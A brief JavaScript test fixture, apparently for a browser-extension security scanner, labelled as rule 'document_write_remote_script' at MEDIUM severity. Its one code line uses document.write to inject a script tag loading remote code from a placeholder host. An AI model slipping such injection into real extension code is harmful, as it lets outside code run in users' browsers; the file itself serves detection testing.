// Shape 4: document.write injecting a remote <script src> —
// document_write_remote_script, MEDIUM. Lives in a popup script so the
// document.write call is plausible (background service workers don't
// have a DOM, so document.write only makes sense in popup/options/CS).
document.write('<script src="https://cdn.example/late.js"></script>');
